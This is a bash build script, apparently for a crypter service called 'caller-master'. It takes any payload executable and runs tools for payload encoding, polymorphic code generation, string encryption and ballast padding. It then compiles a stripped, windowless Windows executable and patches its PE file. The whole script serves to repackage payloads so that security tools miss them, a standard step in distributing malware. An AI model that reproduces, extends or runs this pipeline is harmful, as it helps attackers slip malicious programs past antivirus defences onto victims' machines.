#!/usr/bin/env bash
# caller-master build pipeline (Ubuntu/Linux host → Windows PE).
# Usage: ./scripts/build-pipeline.sh /path/to/payload.exe [/path/to/crypt] [output.exe]

set -euo pipefail

INPUT="${1:-}"
ROOT="${2:-/var/www/html/crypt}"
OUTPUT="${3:-main.exe}"

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WEB_ROOT="${WEB_ROOT:-$(cd "$SCRIPT_DIR/.." && pwd)}"
GOCACHE="${GOCACHE:-$WEB_ROOT/storage/.gocache}"
GOMODCACHE="${GOMODCACHE:-$WEB_ROOT/storage/.gomodcache}"
GOPATH="${GOPATH:-$WEB_ROOT/storage/.gopath}"
GOHOME="/tmp"

if [[ -x /usr/local/go/bin/go ]]; then
  GO="${GO:-/usr/local/go/bin/go}"
else
  GO="${GO:-go}"
fi

if [[ -z "$INPUT" || ! -f "$INPUT" ]]; then
  echo "Usage: $0 payload.exe [crypt-dir] [output.exe]" >&2
  exit 1
fi
if [[ ! -d "$ROOT" ]]; then
  echo "crypt repo not found: $ROOT" >&2
  exit 1
fi

mkdir -p "$GOCACHE" "$GOMODCACHE" "$GOPATH"
for d in "$GOCACHE" "$GOMODCACHE" "$GOPATH"; do
  if [[ ! -w "$d" ]]; then
    echo "not writable: $d (chown -R www-data:www-data $WEB_ROOT/storage)" >&2
    exit 1
  fi
done

export PATH="/usr/local/go/bin:${PATH:-/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin}"

echo "Go: $($GO version)"

INPUT_ABS="$(cd "$(dirname "$INPUT")" && pwd)/$(basename "$INPUT")"
if [[ "$OUTPUT" == /* ]]; then
  OUTPUT_ABS="$(cd "$(dirname "$OUTPUT")" && pwd)/$(basename "$OUTPUT")"
else
  OUTPUT_ABS="$(cd "$ROOT" && pwd)/$OUTPUT"
fi
mkdir -p "$(dirname "$OUTPUT_ABS")"

cd "$ROOT"
rm -f main.exe "$OUTPUT_ABS" 2>/dev/null || true

go_env() {
  env \
    HOME="$GOHOME" \
    GOCACHE="$GOCACHE" \
    GOMODCACHE="$GOMODCACHE" \
    GOPATH="$GOPATH" \
    GOARCH=amd64 \
    CGO_ENABLED=0 \
    "$@"
}

run_host() { echo ">>> $*"; go_env GOOS=linux "$@"; }
run_win()  { echo ">>> $*"; go_env GOOS=windows "$@"; }

run_host "$GO" run ./tools/encode_payload --input "$INPUT_ABS"
run_host "$GO" run ./tools/genpoly
run_host "$GO" run ./tools/strenc
run_host "$GO" run ./tools/genballast
run_win "$GO" build -ldflags="-H windowsgui -s -w" -o "$OUTPUT_ABS" main.go
run_host "$GO" run ./tools/pepatch --file "$OUTPUT_ABS"

echo ""
echo "=== ГОТОВО ==="
echo "$OUTPUT_ABS ($(stat -c%s "$OUTPUT_ABS" 2>/dev/null || stat -f%z "$OUTPUT_ABS") bytes)"
